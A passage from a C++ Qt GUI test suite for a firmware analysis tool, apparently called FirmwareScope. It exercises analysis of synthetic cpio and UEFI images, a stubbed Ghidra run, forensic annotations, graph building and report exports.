        QVERIFY(test::writeFile(basePath, makeCpio(baseEntries)));
        QVERIFY(test::writeFile(targetPath, makeCpio(targetEntries)));
        // Pass the offline advisory dataset via the workspace-independent service path for CLI/GUI parity;
        // GUI uses default scan config, so verify core findings/components without dataset-specific assertion here.
        app_->intelAnalyze(basePath);
        QVERIFY(waitUntil([&]() {
            return app_->intelInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") &&
                   app_->intelSelected().value(QStringLiteral("sha256")).toString().size() == 64;
        }));
        QVERIFY(app_->intelSelected().value(QStringLiteral("findings")).toList().size() >= 3);
        const QString baseKey = app_->intelSelected().value(QStringLiteral("cacheKey")).toString();
        const QString baseSha = app_->intelSelected().value(QStringLiteral("sha256")).toString();
        QVERIFY(baseKey.size() == 64);
        checkQml("intelligence dashboard populated");
        app_->setCurrentPage(QStringLiteral("intelligence"));
        checkQml("intelligence dashboard revisit");

        int sshdNode = -1;
        for (const QVariant &v : app_->intelSelected().value(QStringLiteral("artifacts")).toList()) {
            const QVariantMap a = v.toMap();
            if (a.value(QStringLiteral("path")).toString() == QStringLiteral("/etc/sshd_config"))
                sshdNode = a.value(QStringLiteral("index")).toInt();
        }
        QVERIFY(sshdNode >= 0);
        app_->intelPreviewNode(sshdNode);
        QVERIFY(waitUntil([&]() { return app_->intelPreview().value(QStringLiteral("state")).toString() == QStringLiteral("done"); }));
        QVERIFY(app_->intelPreview().value(QStringLiteral("content")).toString().contains(QStringLiteral("PermitRootLogin")));
        checkQml("intelligence artifact preview");

        const QVariantList high = app_->intelFilterFindings(QStringLiteral("high"), QString(), QString(), QString());
        QVERIFY(high.size() >= 1);
        app_->intelAnalyze(targetPath);
        QVERIFY(waitUntil([&]() {
            return app_->intelInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") &&
                   app_->intelSelected().value(QStringLiteral("sha256")).toString() != baseSha;
        }));
        const QVariantList creds = app_->intelFilterFindings(QString(), QString(), QStringLiteral("credentials"), QString());
        QVERIFY(creds.size() >= 1);
        const QString targetKey = app_->intelSelected().value(QStringLiteral("cacheKey")).toString();
        QVERIFY(targetKey.size() == 64 && targetKey != baseKey);
        app_->intelCompare(baseKey, targetKey);
        QVERIFY(waitUntil([&]() {
            return app_->intelInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") &&
                   app_->intelComparison().value(QStringLiteral("id")).toString().startsWith(QStringLiteral("cmp-"));
        }));
        QVERIFY(app_->intelComparison().value(QStringLiteral("findingsIntroduced")).toInt() >= 0);
        QVERIFY(app_->intelComparison().value(QStringLiteral("findings")).toList().size() >= 2);
        QVERIFY(app_->intelComparisons().size() >= 1);
        checkQml("intelligence comparison populated");

        app_->setCurrentPage(QStringLiteral("intelligence"));
        const QString reportJson = temp_->filePath(QStringLiteral("gui-intel-report.json"));
        const QString reportHtml = temp_->filePath(QStringLiteral("gui-intel-report.html"));
        const QString spdxPath = temp_->filePath(QStringLiteral("gui-intel.spdx.json"));
        const QString cdxPath = temp_->filePath(QStringLiteral("gui-intel.cdx.json"));
        app_->intelExportReport(QStringLiteral("json"), reportJson, false);
        app_->intelExportReport(QStringLiteral("html"), reportHtml, false);
        app_->intelExportSbom(QStringLiteral("spdx"), spdxPath, false);
        app_->intelExportSbom(QStringLiteral("cyclonedx"), cdxPath, false);
        QVERIFY(QFileInfo::exists(reportJson) && QFileInfo::exists(reportHtml) && QFileInfo::exists(spdxPath) && QFileInfo::exists(cdxPath));
        const QJsonObject ro = QJsonDocument::fromJson([&]() {
                                   QFile f(reportJson);
                                   if (f.open(QIODevice::ReadOnly))
                                       return f.readAll();
                                   return QByteArray();
                               }())
                                   .object();
        QCOMPARE(ro.value(QStringLiteral("schema")).toString(), QStringLiteral("firmwarescope.intelligence.report.v1"));
        // 1.6.0 semantic differential payload is included in the comparison.
        const QVariantMap semantic = app_->intelComparison().value(QStringLiteral("semantic")).toMap();
        QCOMPARE(semantic.value(QStringLiteral("schema")).toString(), QStringLiteral("firmwarescope.semantic.intelligence-diff.v1"));
        QVERIFY(semantic.value(QStringLiteral("limitations")).toList().size() >= 4);
        QVERIFY(semantic.value(QStringLiteral("summary")).toMap().contains(QStringLiteral("securityChecks")));

        // Synthetic UEFI image for UEFI explorer, Ghidra RE, forensics and graph tabs.
        const QByteArray pe = makePe64();
        const QByteArray depex = []() {
            QByteArray d;
            d.append('\x02');
            d.append(guidBytes("D2000000-2222-3333-4444-555555555555"));
            d.append('\x08');
            return d;
        }();
        const QByteArray uefiFile = makeFfsFile("D1000000-1111-2222-3333-444444444444", 0x07, 0x00,
                                                makeUiSection("GUI UEFI Driver") + makeSection(0x10, pe) +
                                                    makeSection(0x19, QByteArrayLiteral("OpenSSL 1.1.1w")) + makeSection(0x13, depex));
        const QByteArray uefiBytes = makeFirmwareVolume({uefiFile});
        const QString uefiPath = temp_->filePath(QStringLiteral("gui-intel-uefi.fd"));
        QVERIFY(test::writeFile(uefiPath, uefiBytes));
        app_->intelAnalyze(uefiPath);
        QVERIFY(waitUntil([&]() {
            return app_->intelInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") &&
                   app_->intelSelected().value(QStringLiteral("sha256")).toString() != baseSha &&
                   !app_->intelSelected().value(QStringLiteral("uefi")).toMap().isEmpty();
        }));
        const QVariantMap uefi = app_->intelSelected().value(QStringLiteral("uefi")).toMap();
        QVERIFY(uefi.value(QStringLiteral("moduleCount")).toInt() >= 1);
        QVariantMap uefiModule;
        for (const QVariant &v : uefi.value(QStringLiteral("modules")).toList()) {
            const QVariantMap m = v.toMap();
            if (m.value(QStringLiteral("guid")).toString().compare(QStringLiteral("D1000000-1111-2222-3333-444444444444"), Qt::CaseInsensitive) == 0)
                uefiModule = m;
        }
        QVERIFY(!uefiModule.isEmpty());
        QQuickWindow *window = qobject_cast<QQuickWindow *>(engine_->rootObjects().first());
        QVERIFY(window != nullptr);
        QObject *intelTabsObj = window->findChild<QObject *>(QStringLiteral("intelTabBar"));
        QVERIFY(intelTabsObj != nullptr);
        intelTabsObj->setProperty("currentIndex", 5);
        QTest::qWait(80);
        checkQml("intelligence UEFI modules tab");
        intelTabsObj->setProperty("currentIndex", 6);
        QTest::qWait(80);
        checkQml("intelligence Ghidra reverse engineering tab");

        // Fake isolated Ghidra installation for UI orchestration (java required by adapter).
        if (!QStandardPaths::findExecutable(QStringLiteral("java")).isEmpty()) {
            const QString fakeRoot = temp_->filePath(QStringLiteral("gui-intel-ghidra"));
            QDir().mkpath(fakeRoot + QStringLiteral("/Ghidra"));
            QDir().mkpath(fakeRoot + QStringLiteral("/support"));
            QVERIFY(test::writeFile(fakeRoot + QStringLiteral("/Ghidra/application.properties"), QByteArrayLiteral("application.version=10.4.2-FAKE\n")));
            const QString peSha = QString::fromLatin1(QCryptographicHash::hash(pe, QCryptographicHash::Sha256).toHex());
            QByteArray exportJson = QByteArrayLiteral(R"JSON({
  "schema": "firmwarescope.ghidra.export.v1",
  "generator": "FirmwareScopeExport.java",
  "program": {"name": "gui.efi", "language": "x86:LE:64:default", "compiler": "windows", "executableFormat": "PE32+", "imageBase": "0x140000000", "entryPoint": "0x140001000", "sha256": "")JSON");
            exportJson = QByteArray(exportJson).replace("\"sha256\": \"\"", QByteArray("\"sha256\": \"") + peSha.toLatin1() + QByteArray("\""));
            exportJson += QByteArrayLiteral(R"JSON(},
  "sections": [{"name": ".text", "start": "0x140001000", "end": "0x1400010ff", "initialized": true, "readable": true, "writable": false, "executable": true}],
  "functions": [{"name": "GUI_UefiEntry", "entry": "0x140001000", "signature": "int GUI_UefiEntry(void)", "callingConvention": "",
     "decompiled": "int GUI_UefiEntry(void)\n{\n  return 0;\n}\n", "parameters": [],
     "instructions": [{"address": "0x140001000", "mnemonic": "RET", "operands": "", "bytes": "c3"}],
     "basicBlocks": [], "callers": [], "callees": [], "xrefs": [], "constants": [], "labels": [], "external": false, "thunk": false}],
  "symbols": [{"name": "GUI_UefiEntry", "address": "0x140001000", "type": "Function", "namespace": "Global"}],
  "dataTypes": [], "warnings": [], "errors": []
})JSON");
            const QByteArray script = QByteArrayLiteral("#!/bin/sh\nout=\"\"\nprev=\"\"\nfor a in \"$@\"; do\n  if [ \"$prev\" = \"FirmwareScopeExport.java\" ]; then out=\"$a\"; fi\n  prev=\"$a\"\ndone\nif [ -z \"$out\" ]; then exit 9; fi\ncat > \"$out\" <<'FSEXPORT_JSON'\n") + exportJson + QByteArrayLiteral("\nFSEXPORT_JSON\nexit 0\n");
            const QString scriptPath = fakeRoot + QStringLiteral("/support/analyzeHeadless");
            QVERIFY(test::writeFile(scriptPath, script));
            QFile::setPermissions(scriptPath, QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner | QFileDevice::ReadGroup | QFileDevice::ExeGroup | QFileDevice::ReadOther | QFileDevice::ExeOther);
            app_->setGhidraInstallDir(fakeRoot);
            app_->intelCheckGhidraEnvironment();
            QVERIFY(app_->intelGhidraInfo().value(QStringLiteral("ok")).toBool());
            app_->intelRunGhidra(uefiModule.value(QStringLiteral("id")).toString());
            QVERIFY(waitUntil([&]() {
                const QString st = app_->intelGhidraInfo().value(QStringLiteral("state")).toString();
                return st == QStringLiteral("completed") || st == QStringLiteral("failed") || st == QStringLiteral("unsupported") || st == QStringLiteral("cached");
            }));
            QVERIFY2(app_->intelGhidraInfo().value(QStringLiteral("ok")).toBool(), qPrintable(app_->intelGhidraInfo().value(QStringLiteral("error")).toString()));
            QCOMPARE(app_->intelGhidraInfo().value(QStringLiteral("state")).toString(), QStringLiteral("completed"));
            QVERIFY(app_->intelGhidraRuns().size() >= 1);
            QTest::qWait(80);
            checkQml("intelligence Ghidra run populated");
        }

        // Forensics workspace: create investigation, link immutable evidence, annotate, timeline, report.
        intelTabsObj->setProperty("currentIndex", 7);
        QTest::qWait(80);
        checkQml("intelligence forensics tab");
        app_->intelCreateInvestigation(QStringLiteral("GUI forensic investigation"), QStringLiteral("Synthetic investigation"));
        const QString invId = app_->intelInvestigation().value(QStringLiteral("id")).toString();
        QVERIFY(!invId.isEmpty());
        app_->intelLinkSelectedEvidence();
        QCOMPARE(app_->intelInvestigation().value(QStringLiteral("evidence")).toList().size(), 1);
        app_->intelAddAnnotation(QStringLiteral("Analyst note: declared DXE driver requires provenance review."), QStringLiteral("hypothesis"),
                                 QStringLiteral("uefi_module"), uefiModule.value(QStringLiteral("id")).toString(), QString(),
                                 QStringLiteral("boot,uefi"), QStringLiteral("2026-01-02T03:04:05Z"));
        QCOMPARE(app_->intelAnnotations().size(), 1);
        const QVariantMap tl = app_->intelTimeline();
        QVERIFY(tl.value(QStringLiteral("analystEvents")).toList().size() == 1);
        QVERIFY(tl.value(QStringLiteral("limitations")).toList().size() >= 1);
        checkQml("intelligence forensics populated");
        const QString forensicReport = temp_->filePath(QStringLiteral("gui-intel-forensic.json"));
        app_->intelExportForensicReport(QStringLiteral("json"), forensicReport, false);
        QVERIFY(waitUntil([&]() {
            const QString st = app_->intelForensicsReport().value(QStringLiteral("state")).toString();
            return st == QStringLiteral("done") || st == QStringLiteral("failed");
        },
                          20000));
        QCOMPARE(app_->intelForensicsReport().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(QFileInfo::exists(forensicReport));
        const QJsonObject fro = QJsonDocument::fromJson([&]() {
                                    QFile f(forensicReport);
                                    if (f.open(QIODevice::ReadOnly))
                                        return f.readAll();
                                    return QByteArray();
                                }())
                                    .object();
        QCOMPARE(fro.value(QStringLiteral("schema")).toString(), QStringLiteral("firmwarescope.forensics.report.v1"));
        QVERIFY(fro.value(QStringLiteral("mutableAnnotations")).toObject().value(QStringLiteral("annotations")).toArray().size() == 1);

        // Relationship graph tab with bounded graph build, selection and export.
        intelTabsObj->setProperty("currentIndex", 8);
        QTest::qWait(80);
        checkQml("intelligence graph tab empty");
        app_->intelBuildGraph(true, QString(), QStringLiteral("all"), true, 120);
        QVERIFY(waitUntil([&]() {
            const QString st = app_->intelGraph().value(QStringLiteral("state")).toString();
            return st == QStringLiteral("done") || st == QStringLiteral("failed");
        },
                          20000));
        QCOMPARE(app_->intelGraph().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->intelGraph().value(QStringLiteral("nodeCount")).toInt() >= 4);
        const QVariantList graphNodes = app_->intelGraph().value(QStringLiteral("graph")).toMap().value(QStringLiteral("nodes")).toList();
        QVERIFY(!graphNodes.isEmpty());
        app_->intelSelectGraphNode(graphNodes.front().toMap().value(QStringLiteral("id")).toString());
        QVERIFY(!app_->intelGraphSelection().isEmpty());
        checkQml("intelligence graph populated");
        const QString graphJsonPath = temp_->filePath(QStringLiteral("gui-intel-graph.json"));
        const QString graphDotPath = temp_->filePath(QStringLiteral("gui-intel-graph.dot"));
        app_->intelExportGraph(QStringLiteral("json"), graphJsonPath, false);
        app_->intelExportGraph(QStringLiteral("dot"), graphDotPath, false);
        QVERIFY(QFileInfo::exists(graphJsonPath) && QFileInfo::exists(graphDotPath));
        {
            QFile gf(graphDotPath);
            QVERIFY(gf.open(QIODevice::ReadOnly));
            QVERIFY(gf.readAll().startsWith("digraph FirmwareScopeIntelligence"));
        }
        app_->intelSelectAnalysis(baseKey);
        QCOMPARE(app_->intelSelected().value(QStringLiteral("cacheKey")).toString(), baseKey);
        checkQml("intelligence analysis reselected");
        QVERIFY(!QDir(QDir(ws).filePath(QStringLiteral(".artifacts/scratch"))).entryList(QDir::Dirs | QDir::NoDotAndDotDot).contains(QRegularExpression(QStringLiteral("^intel-"))));
    }

    void cleanupTestCase()
    {
        engine_.reset();
        app_.reset();
        if (temp_) {
            const bool cleaned = temp_->cleanup();
            temp_.reset();
            QVERIFY2(cleaned, "owned GUI test scratch workspace cleanup failed (see stderr)");
        }
        qInstallMessageHandler(nullptr);
    }
};

int main(int argc, char **argv)
{
    GuiScratch runtimeScratch(QStringLiteral("gui-runtime"));
    if (!runtimeScratch.isValid()) {
        std::fprintf(stderr, "Cannot create owned GUI runtime scratch workspace.\n");
        return 2;
    }
    const QString root = runtimeScratch.path();
    QDir().mkpath(root + QStringLiteral("/config"));
    QDir().mkpath(root + QStringLiteral("/data"));
    QDir().mkpath(root + QStringLiteral("/cache"));
    qputenv("XDG_CONFIG_HOME", (root + QStringLiteral("/config")).toUtf8());
    qputenv("XDG_DATA_HOME", (root + QStringLiteral("/data")).toUtf8());
    qputenv("XDG_CACHE_HOME", (root + QStringLiteral("/cache")).toUtf8());
    QApplication application(argc, argv);
    QCoreApplication::setOrganizationName(QStringLiteral("FirmwareScopeTests"));
    QCoreApplication::setApplicationName(QStringLiteral("FirmwareScopeGuiTests"));
    GuiTests tests;
    const int result = QTest::qExec(&tests, argc, argv);
    const bool cleaned = runtimeScratch.cleanup();
    return result != 0 ? result : (cleaned ? 0 : 1);
}

#include "tst_gui.moc"
